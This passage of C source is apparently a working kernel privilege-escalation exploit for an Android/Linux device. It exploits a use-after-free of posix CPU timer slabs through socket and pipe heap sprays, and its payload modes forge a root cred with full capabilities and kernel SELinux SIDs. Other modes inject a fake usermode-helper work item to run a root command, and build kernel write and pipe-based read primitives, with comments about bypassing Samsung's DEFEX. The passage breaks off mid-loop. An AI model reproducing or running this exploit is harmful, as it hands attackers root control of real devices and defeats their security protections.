 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 8; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

/*
 * Order-0 reclaim channel (GhostKey reclaim_pipe).  A pipe write of a 4KB
 * buffer allocates an order-0 pipe page holding our bytes.  V's freed
 * posix_timers_cache slab is order-1, so it splits into two order-0 pages in
 * the buddy; an order-0 pipe page then lands on the half containing the stale
 * node.  Copy a whole page with the fake node at the node's 4KB offset into
 * each pipe buffer.
 */
static int g_pspray[PIPE_SPRAY_N][2];
static int g_npspray;

/*
 * Diagnostic: dump every trace line mentioning the victim pfn so we can see
 * exactly which alloc/free touched V's page (order, pid) and whether it was
 * our spray's payload frag or something else.
 *
 * [trace] diagnostics commented out -- bring-up is done, the dump is pure
 * noise (and scans up to 200k trace lines per call).  Restore the body
 * below to re-enable.
 */
static void dump_victim_trace(unsigned long long pfn)
{
    (void)pfn;
    /*
    char line[768];
    char needle[40];
    FILE *f = fopen(TR "/trace", "r");
    int shown = 0, scanned = 0;

    if (!f)
        return;
    snprintf(needle, sizeof(needle), "pfn=%#llx", pfn);
    logf("[trace] --- events mentioning %s ---\n", needle);
    while (fgets(line, sizeof(line), f) && shown < 24 && scanned < 200000)
    {
        scanned++;
        if (strstr(line, needle))
        {
            logf("[trace] %s", line);
            shown++;
        }
    }
    fclose(f);
    logf("[trace] --- end (%d lines, scanned %d) ---\n", shown, scanned);
    */
}

static void pipe_spray(unsigned node_off, unsigned long long target)
{
    unsigned char page[4096];

    if (node_off + 24 > 4096)
        return;
    memset(page, 0, sizeof(page));
    {
        uint64_t *node = (uint64_t *)(page + node_off);

        node[0] = 0;
        node[1] = 0;
        node[2] = target;
    }
    /* Create the pipes once; later calls only append pages (a full pipe
     * just returns EAGAIN, and re-calling pipe() on the same slot would
     * leak the old fds and their kernel pages). */
    if (!g_npspray)
    {
        for (int i = 0; i < PIPE_SPRAY_N; i++)
        {
            if (pipe(g_pspray[i]))
                break;
            fcntl(g_pspray[i][1], F_SETFL, O_NONBLOCK);
            fcntl(g_pspray[i][0], F_SETFL, O_NONBLOCK);
            g_npspray++;
        }
    }
    for (int i = 0; i < g_npspray; i++)
        for (int k = 0; k < PIPE_PAGES_PER; k++)
            if (write(g_pspray[i][1], page, 4096) != 4096)
                break;
}

/*
 * Free the pages one spray left queued.  Without this each plant attempt
 * pins ~1.5-2GB of skb data; the fake-mode stage writes (times retries)
 * then exhaust memory and the kernel panics with "System is deadlocked on
 * memory".  `fake` selects which pool to drain: the fake-cred pool may only
 * be drained on FAILED attempts (a success holds the live fake cred).
 */
static void drain_spray(int fake)
{
    static unsigned char sink[65536];
    int (*pool)[2] = fake ? g_fpool : g_pool;
    int n = fake ? g_fpool_n : g_pool_n;

    for (int i = 0; i < n; i++)
    {
        ssize_t rd;

        do
            rd = recv(pool[i][1], sink, sizeof(sink), MSG_DONTWAIT);
        while (rd > 0);
    }
    if (!fake)
    {
        for (int i = 0; i < g_npspray; i++)
        {
            ssize_t rd;

            do
                rd = read(g_pspray[i][0], sink, sizeof(sink));
            while (rd > 0);
        }
    }
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    atomic_store(&g_spray_ready[a->idx], 1);
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        usleep(200);
    if (atomic_load(&g_stop_spray))
        return NULL;
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)send(a->pool[k][0], a->payload, SOCKBUF,
                   MSG_DONTWAIT | MSG_NOSIGNAL);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)send(a->pool[k][0], a->payload, SOCKBUF,
                   MSG_DONTWAIT | MSG_NOSIGNAL);
        w++;
    }
    return NULL;
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw,
                      unsigned long long static_target)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int created[SPRAY_THREADS] = {0};
    int use_alt_pool = mode == 2 || (mode == 6 && g_use_alt_pool);
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write_nointr(ack_p[1], "A", 1) != 1)
    {
        trace_stop();
        close(g_timer_go_w);
        g_timer_go_w = -1;
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d ack failed before trigger\n", tag);
        return;
    }
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
    {
        trace_stop();
        close(g_timer_go_w);
        g_timer_go_w = -1;
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d exec tid not received before trigger\n", tag);
        return;
    }

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (nrec != NTIMERS || !site0 ||
        !pointers_unique(ptrs, NTIMERS))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d invalid timer capture (recs=%d/%d unique=%d)\n",
             tag, nrec, NTIMERS,
             nrec == NTIMERS ? pointers_unique(ptrs, NTIMERS) : 0);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base || base != g_base ||
            base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep != NTIMERS || !pointers_unique(kept, NTIMERS))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d incomplete filtered capture (kept=%d/%d)\n",
             tag, nkeep, NTIMERS);
        return;
    }
    V = kept[VICTIM_IDX];
    if (V < PAGE_OFFSET || V >= 0xffffffc000000000ULL ||
        V - g_base < MEMSTART_ADDR)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim outside validated linear map: %#llx\n",
             tag, V);
        return;
    }
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    if (slab_own != (int)(0x2000 / TIMER_ALLOC))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim slab shared (%d/%d); safe retry\n",
             tag, slab_own, (int)(0x2000 / TIMER_ALLOC));
        res->retry = 1;
        return;
    }
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    {
        unsigned long long slide = site0 - STATIC_TIMER_SITE;

        if ((int64_t)slide < -0x2000000LL ||
            (int64_t)slide > 0x2000000LL ||
            (slide & 0xffffULL) || (g_slide_set && slide != g_slide))
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d slide mismatch site=%#llx slide=%#llx "
                 "expected=%#llx\n", tag, site0, slide, g_slide);
            return;
        }
        g_slide = slide;
        g_slide_set = 1;
    }
    /* Static target: resolve against the slide learned from this plant. */
    if (static_target)
        target = static_target + (unsigned long long)g_slide;

    unsigned long long page = V & ~0x1fffULL;
    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            /*
             * The posix-cpu-timers exit loop keeps deleting head->next and
             * timerqueue_del() first does head->next = rb_next(node).
             * rb_next() returns NULL only for an RB_EMPTY_NODE, i.e. when
             * the parent color equals the node address.  Therefore the
             * value rb_erase() writes into task->cred (the parent color)
             * has to be the node address itself, and the fake cred must be
             * overlaid on the stale node.  That takes the
             * WARN_ON_ONCE(RB_EMPTY_NODE) in timerqueue_del; calling it is
             * safe because the fake path pre-zeroes panic_on_warn.
             *
             * After the erase (6.1 cred layout):
             *   +0x00 usage|uid = parent color A (uid is dirty)
             *   +0x08 gid|suid  = target, written by __rb_change_child
             *   +0x10 sgid|euid = rb_left (target)
             * uid and euid are repaired by later zero plants; suid/sgid
             * keep the target value, which is harmless for the exec.
             */
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + 0xb0 > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b < off + 0xb0 && off < b + 0x40)
                    continue;
                blob = b;
                fit = 1;
                break;
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            {
                unsigned char *pc = payload + off;

                build_payload(payload, off, V + 0x78, target);
                /* The node fields at +0x00 and +0x10 are already set; fill
                 * in the rest of the fake cred around them. */
                *(unsigned long long *)(pc + 0x28) = FULLCAP; /* inherit */
                *(unsigned long long *)(pc + 0x30) = FULLCAP; /* permitted */
                *(unsigned long long *)(pc + 0x38) = FULLCAP; /* effective */
                *(unsigned long long *)(pc + 0x40) = FULLCAP; /* bset */
                *(unsigned long long *)(pc + 0x48) = FULLCAP; /* ambient */
                *(unsigned long long *)(pc + 0x78) = page + blob;
                *(unsigned long long *)(pc + 0x80) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(pc + 0x88) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(pc + 0x90) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(pc + 0x98) =
                    INIT_GROUPS_STATIC + g_slide;
                *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                    SELINUX_SID_KERNEL;                    /* osid */
                *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                    SELINUX_SID_KERNEL;                    /* sid */
                logf("[+] plant%d fake cred at=%#llx blob=%#zx "
                     "sec=%#llx\n", tag, V + 0x78, blob, page + blob);
            }
        }
        else if (mode == 3)
        {
            /*
             * UMH injection (fusion-s24u port).  The fake work_struct lives
             * at page+ROOT_UMH_WORK_OFF and umh_kernel_data at
             * page+ROOT_UMH_DATA_OFF, both fully under our control.  The
             * rb node is prepared with:
             *   parent_color = &work->entry  -> the primitive writes this
             *                                    value to rb_left (the
             *                                    worklist next field)
             *   rb_left      = worklist      -> worklist->next = &entry
             *   side effect: *(parent+8) = work+0x10 sets entry.prev
             * Side effects all land inside our page or restore the empty
             * list, so nothing outside is corrupted.
             *
             * g_umh_pipe uses the safe self-parent rb node (parent = node,
             * so RB_EMPTY_NODE makes rb_next() NULL) and instead links the
             * worklist later with the fake pipe_buffer write primitive.
             * The node address is written into pipe->bufs, as in the
             * ordinary pipe-read plant.
             */
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long work = page + ROOT_UMH_WORK_OFF;
            unsigned long long entry = work + WORK_ENTRY_OFF;
            unsigned long long data = page + ROOT_UMH_DATA_OFF;
            unsigned char *pc = payload + off;
            struct umh_kernel_data ud;

            if (g_umh_pipe)
            {
                unsigned long long wl = g_umh_pool + POOL_WORKLIST_OFF;
                unsigned long long phys = wl - LINEAR_MAP_BASE;
                unsigned long long pfn = phys >> 12;
                unsigned long long spage = VMEMMAP_BASE +
                    (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
                unsigned int poff = (unsigned int)(phys & 0xfffULL);

                build_payload(payload, off, V + 0x78, target);
                memset(payload + off + PIPE_BUF_FAKE_OFF, 0, 0x28);
                *(unsigned long long *)(payload + off + PIPE_BUF_FAKE_OFF +
                                        0x00) = spage;
                *(unsigned int *)(payload + off + PIPE_BUF_FAKE_OFF +
                                  0x08) = poff;
                *(unsigned int *)(payload + off + PIPE_BUF_FAKE_OFF +
                                  0x0c) = 0;
                *(unsigned long long *)(payload + off + PIPE_BUF_FAKE_OFF +
                                        0x10) =
                    ANON_PIPE_BUF_OPS_STATIC + g_slide;
                *(unsigned int *)(payload + off + PIPE_BUF_FAKE_OFF +
                                  0x18) = 0x10; /* CAN_MERGE */
                logf("[+] plant%d umh-pipe wl=%#llx spage=%#llx off=%#x\n",
                     tag, wl, spage, poff);
            }
            else
                build_payload(payload, off, entry, target);
            memset(&ud, 0, sizeof(ud));
            snprintf(ud.path, sizeof(ud.path), "%s", ROOT_UMH_PATH);
            snprintf(ud.arg, sizeof(ud.arg), "-c");
            if (snprintf(ud.command, sizeof(ud.command), "%s",
                         g_umh_ksu ? KSU_UMH_COMMAND :
                                     ROOT_UMH_COMMAND) >=
                (int)sizeof(ud.command))
                park_forever("umh command truncated");
            {
                unsigned long long completion_addr =
                    data + __builtin_offsetof(struct umh_kernel_data,
                                              completion);
                unsigned long long path_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, path);
                unsigned long long arg_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, arg);
                unsigned long long command_addr =
                    data + __builtin_offsetof(struct umh_kernel_data,
                                              command);
                unsigned long long argv_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, argv);
                unsigned long long envp_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, envp);

                ud.completion.next = completion_addr +
                    __builtin_offsetof(struct umh_completion, next);
                ud.completion.prev = ud.completion.next;
                ud.argv[0] = path_addr;
                ud.argv[1] = arg_addr;
                ud.argv[2] = command_addr;
                ud.argv[3] = 0;
                ud.envp[0] = 0;
                (void)envp_addr;
            }
            memcpy(payload + ROOT_UMH_DATA_OFF, &ud, sizeof(ud));
            /* fake work_struct: data = fake_pwq|1<<4|5 (pwq ptr + color 1 +
             * WORK_STRUCT_PENDING_LY|NO_POOL sentinel), entry.next/prev =
             * worklist (self-empty on list_del), func = UMH exec work. */
            {
                unsigned long long fake_pwq = page + ROOT_UMH_PWQ_OFF;
                unsigned long long *w = (unsigned long long
                                         *)(payload + ROOT_UMH_WORK_OFF);

                memset(w, 0, 48);
                w[0] = fake_pwq | 0x15;    /* data: pwq|color<<4|5 */
                if (g_umh_pipe)
                {
                    unsigned long long wl =
                        g_umh_pool + POOL_WORKLIST_OFF;

                    w[1] = wl;             /* entry.next = worklist */
                    w[2] = wl;             /* entry.prev = worklist */
                }
                else
                {
                    w[1] = target;         /* entry.next = worklist */
                    w[2] = target;         /* entry.prev = worklist */
                }
                w[3] = UMH_EXEC_WORK_STATIC + g_slide; /* func */
                /* fake pwq: ->wq must be the real system_unbound_wq so the
                 * flags read succeeds; refcnt/colors are page-local. */
                {
                    unsigned long long *p = (unsigned long long
                                             *)(payload + ROOT_UMH_PWQ_OFF);

                    memset(payload + ROOT_UMH_PWQ_OFF, 0, 0x80);
                    p[PWQ_POOL_OFF / 8] = g_umh_pool;
                    p[PWQ_WQ_OFF / 8] = g_umh_wq;
                    /*
                     * pwq_dec_nr_in_flight() tests
                     * list_empty(&pwq->inactive_works) after decrementing
                     * nr_active.  A zeroed list head reads as a non-empty
                     * list (next=NULL != head) and sends the worker into
                     * pwq_activate_inactive_work(NULL), so make every list
                     * head in the fake pwq self-linked.
                     */
                    *(unsigned long long *)(payload + ROOT_UMH_PWQ_OFF +
                                            0x68) = fake_pwq + 0x68;
                    *(unsigned long long *)(payload + ROOT_UMH_PWQ_OFF +
                                            0x70) = fake_pwq + 0x68;
                    *(unsigned long long *)(payload + ROOT_UMH_PWQ_OFF +
                                            0x78) = fake_pwq + 0x78;
                    *(unsigned long long *)(payload + ROOT_UMH_PWQ_OFF +
                                            0x80) = fake_pwq + 0x78;
                    *(unsigned long long *)(payload + ROOT_UMH_PWQ_OFF +
                                            0x88) = fake_pwq + 0x88;
                    *(unsigned long long *)(payload + ROOT_UMH_PWQ_OFF +
                                            0x90) = fake_pwq + 0x88;
                    /* refcnt must not hit zero when the worker drops the
                     * fake work; otherwise put_pwq() frees page-local
                     * garbage. */
                    *(unsigned int *)(payload + ROOT_UMH_PWQ_OFF + 0x18) = 2;
                    *(unsigned int *)(payload + ROOT_UMH_PWQ_OFF +
                                      PWQ_WORK_COLOR_OFF) = 1;
                    *(unsigned int *)(payload + ROOT_UMH_PWQ_OFF +
                                      PWQ_NR_IN_FLIGHT_OFF + 4) = 1;
                    *(unsigned int *)(payload + ROOT_UMH_PWQ_OFF +
                                      PWQ_NR_ACTIVE_OFF) = 1;
                    *(unsigned int *)(payload + ROOT_UMH_PWQ_OFF +
                                      PWQ_MAX_ACTIVE_OFF) = 8;
                }
            }
            /* fake subprocess_info laid out at the work_struct: work(48)
             * then complete/path/argv/envp/wait/retval/init/cleanup/data
             * (fusion-s24u layout, verified against this kernel). */
            {
                unsigned long long *s = (unsigned long long
                                         *)(payload + ROOT_UMH_WORK_OFF);
                unsigned long long completion_addr =
                    data + __builtin_offsetof(struct umh_kernel_data,
                                              completion);
                unsigned long long path_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, path);
                unsigned long long argv_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, argv);
                unsigned long long envp_addr =
                    data + __builtin_offsetof(struct umh_kernel_data, envp);

                /* s[0..5] are work->data/entry/func (already set). */
                s[6] = completion_addr;     /* complete */
                s[7] = path_addr;           /* path */
                s[8] = argv_addr;           /* argv */
                s[9] = envp_addr;           /* envp */
                /* wait = UMH_WAIT_EXEC(1)? fusion uses 0 (async): the
                 * kernel kfree's the info itself after exec. */
                *(int *)(payload + ROOT_UMH_WORK_OFF + 48 + 32) = 0;
            }
            /* rb node: parent_color = entry (color bits 0) */
            (void)pc;
            logf("[+] plant%d umh work=%#llx entry=%#llx data=%#llx "
                 "func=%#llx\n", tag, work, entry, data,
                 UMH_EXEC_WORK_STATIC + g_slide);
        }
        else if (mode == 4)
        {
            /*
             * Arbitrary "non-zero pointer" write: rb_erase writes
             * parent_color (= our page address, non-zero) into rb_left
             * (the target).  parent = parent_color & ~3 points into our
             * page, so the __rb_change_child side effect
             * (*(parent+8) = rb_left) lands on payload+0x1008 - harmless.
             * Used for DEFEX gates that test != 0.
             */
            unsigned long long page = V & ~0x1fffULL;

            build_payload(payload, off, page + 0x1000, target);
            logf("[+] plant%d arb write target=%#llx value=%#llx\n",
                 tag, target, page + 0x1000);
        }
        else if (mode == 6)
        {
            /*
             * Pipe read primitive.  rb_erase writes our page address into
             * pipe->bufs; the parent+8 side effect lands on fake buffer 0
             * (unused because pipe->tail is moved to 1).  The fake
             * pipe_buffer at page+0x28 points at the struct page that
             * contains SYSTEM_UNBOUND_WQ_STATIC; pipe_read() then copies
             * that kernel page to userspace.
             */
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long spage = 0;
            unsigned int poff = 0;

            if (g_pipe_self)
            {
                unsigned long long pfn = (page - g_base) >> 12;

                spage = VMEMMAP_BASE +
                    (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
                poff = 0;
            }
            else if (g_pipe_target_page)
            {
                spage = g_pipe_target_page;
                poff = g_pipe_target_off;
            }
            else
            {
                unsigned long long phys =
                    g_phys_load +
                    (SYSTEM_UNBOUND_WQ_STATIC - KERNEL_VA_BASE);
                unsigned long long pfn = phys >> 12;

                spage = VMEMMAP_BASE +
                    (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
                poff = (unsigned int)(phys & 0xfffULL);
                logf("[+] readwq phys=%#llx spage=%#llx poff=%#x\n",
                     phys, spage, poff);
            }

            if (off + PIPE_BUF_FAKE_OFF + 0x28 > 0x2000)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            /*
             * Self-parent node (same trick as the fake cred): rb_erase
             * writes the node address (V+0x78) into pipe->bufs.  The fake
             * pipe_buffer array therefore starts at the node, and buffer 1
             * (used because pipe->tail == 1) lives at node+0x28.
             */
            build_payload(payload, off, V + 0x78, target);
            memset(payload + off + PIPE_BUF_FAKE_OFF, 0, 0x28);
            *(unsigned long long *)(payload + off + PIPE_BUF_FAKE_OFF +
                                    0x00) = spage;
            *(unsigned int *)(payload + off + PIPE_BUF_FAKE_OFF + 0x08) =
                poff;
            *(unsigned int *)(payload + off + PIPE_BUF_FAKE_OFF + 0x0c) =
                g_pipe_write ? 0 : 0x1000;
            *(unsigned long long *)(payload + off + PIPE_BUF_FAKE_OFF +
                                    0x10) =
                ANON_PIPE_BUF_OPS_STATIC + g_slide;
            *(unsigned int *)(payload + off + PIPE_BUF_FAKE_OFF + 0x18) =
                g_pipe_write ? 0x10 : 0; /* PIPE_BUF_FLAG_CAN_MERGE */
            if (g_pipe_self)
                *(unsigned long long *)(payload + 0x00) =
                    0x1122334455667788ULL;
            logf("[+] plant%d pipe page=%#llx node=%#llx off=%#x "
                 "spage=%#llx ops=%#llx\n", tag, page, V + 0x78, poff,
                 spage, ANON_PIPE_BUF_OPS_STATIC + g_slide);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx fake=%#llx node=%#llx pfn=%#llx "
             "slab=%#llx slide=%#llx recs=%d slab_own=%d/%d base=%#llx\n",
             tag, V, V + 0x78, V + 0x78, pfn, slab_pfn, g_slide,
             nrec, slab_own, (int)(0x2000 / TIMER_ALLOC), g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int (*pool)[2] = use_alt_pool ? g_fpool : g_pool;
        int pool_n = use_alt_pool ? g_fpool_n : g_pool_n;
        int per = pool_n / SPRAY_THREADS;
        int setup_ok = pool_n >= SPRAY_THREADS && per > 0 &&
                       g_timer_go_w >= 0;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].pool = pool;
            args[i].pool_n = pool_n;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            atomic_store(&g_spray_ready[i], 0);
            if (!setup_ok ||
                pthread_create(&th[i], NULL, spray_thread, &args[i]) != 0)
            {
                setup_ok = 0;
                break;
            }
            created[i] = 1;
        }
        for (int spin = 0; setup_ok && spin < 5000; spin++)
        {
            int ready = 0;

            for (int i = 0; i < SPRAY_THREADS; i++)
                if (created[i] &&
                    atomic_load(&g_spray_tids[i]) > 0 &&
                    atomic_load(&g_spray_ready[i]) == 1)
                    ready++;
            if (ready == SPRAY_THREADS)
                break;
            if (spin == 4999)
                setup_ok = 0;
            else
                usleep(100);
        }
        if (!setup_ok)
        {
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            for (int i = 0; i < SPRAY_THREADS; i++)
                if (created[i])
                    pthread_join(th[i], NULL);
            trace_stop();
            if (g_timer_go_w >= 0)
            {
                close(g_timer_go_w);
                g_timer_go_w = -1;
            }
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            drain_spray(use_alt_pool);
            free(payload);
            logf("[-] plant%d spray setup failed before trigger\n", tag);
            res->retry = 1;
            return;
        }
    }
    /*
     * Phase 1 must already be allocating when do_exit() frees the victim
     * slab.  Starting it only after observing the zombie leaves a window in
     * which unrelated system allocations can take the page first.
     */
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write_nointr(g_timer_go_w, "x", 1) != 1)
        {
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            for (int i = 0; i < SPRAY_THREADS; i++)
                if (created[i])
                    pthread_join(th[i], NULL);
            trace_stop();
            close(g_timer_go_w);
            g_timer_go_w = -1;
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            drain_spray(use_alt_pool);
            free(payload);
            logf("[-] plant%d timer-go failed before trigger\n", tag);
            res->retry = 1;
            return;
        }
        close(g_timer_go_w);
        g_timer_go_w = -1;
        logf("[+] plant%d phase-1 spray and timer-go released\n", tag);
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        /*
         * The trigger never exited, so the exec/kill chain stalled and
         * timer-go was already written.  If the exec thread (etid) still
         * exists, de_thread() has not run: exec has not reached
         * posix_cpu_timers_exit(), the timers are still live and a normal
         * kill/reap will dequeue them through siglock, without touching a
         * stale node.  That makes the retry safe.
         */
        int exec_tid_alive = etid &&
                             syscall(SYS_tgkill, T, etid, 0) == 0;

        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            if (created[i])
                pthread_join(th[i], NULL);
        drain_spray(use_alt_pool);
        trace_stop();
        if (exec_tid_alive)
        {
            /*
             * Kill the stalled trigger to stop its helpers, but do not
             * reap it: an unreaped zombie keeps a possibly stale node
             * untouched, because cleanup_timerqueue() only runs from
             * release_task().  That makes the retry safe even if the
             * exec teardown raced with the check above.
             */
            kill(T, SIGKILL);
            logf("[-] plant%d no zombie (code=%d status=%d, etid=%d "
                 "still alive); killed, zombie held, retryable\n",
                 tag, si.si_code, si.si_status, etid);
            g_held++;
            res->retry = 1;
            return;
        }
        logf("[-] plant%d no zombie (code=%d status=%d); holding child\n",
             tag, si.si_code, si.si_status);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            if (created[i])
                pthread_join(th[i], NULL);
        drain_spray(use_alt_pool);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap code=%d status=%d not SIGKILL; holding zombie\n",
             tag, si.si_code, si.si_status);
        g_held++;
        return;
    }
    /*
     * Order-1 reclaim only: android.hardwar consumes order-0 pages as soon as
     * V's slab splits, so an order-0 spray loses the race.  An order-1 frag
     * claims the whole freed slab before it ever splits.  Phase 1 must already
     * be spraying when the free happens (no free-detect delay), so keep both
     * phases running continuously.
     */
    atomic_store(&g_burst, 1);
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
                dump_victim_trace(slab_pfn);
            }
            else if (!free_seen &&
